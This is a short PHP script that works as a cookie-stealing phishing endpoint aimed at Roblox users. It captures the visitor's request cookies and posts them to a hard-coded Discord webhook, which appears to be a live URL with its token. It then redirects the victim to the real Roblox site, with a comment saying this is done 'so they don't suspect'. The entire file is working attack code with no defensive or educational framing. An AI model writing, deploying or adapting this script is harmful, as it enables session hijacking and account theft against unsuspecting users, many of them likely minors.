<?php
// Extract cookies from the request
$cookies = $_SERVER['HTTP_COOKIE'] ?? 'No cookies';

// Send to Discord webhook
$webhook = "https://discord.com/api/webhooks/1506644991470993468/TPyAXythJ1i-smPqX_ndXJyEhXiSuhf2lFo8ZtoHVQQOWyyNHtGAkq4tY7WH6lsEqTcq";
$data = json_encode([
    'content' => "```\nCookies captured:\n" . print_r($cookies, true) . "\n```"
]);

$ch = curl_init($webhook);
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
curl_exec($ch);
curl_close($ch);

// Redirect to real ROBLOX so they don't suspect
header('Location: https://www.roblox.com');
?>
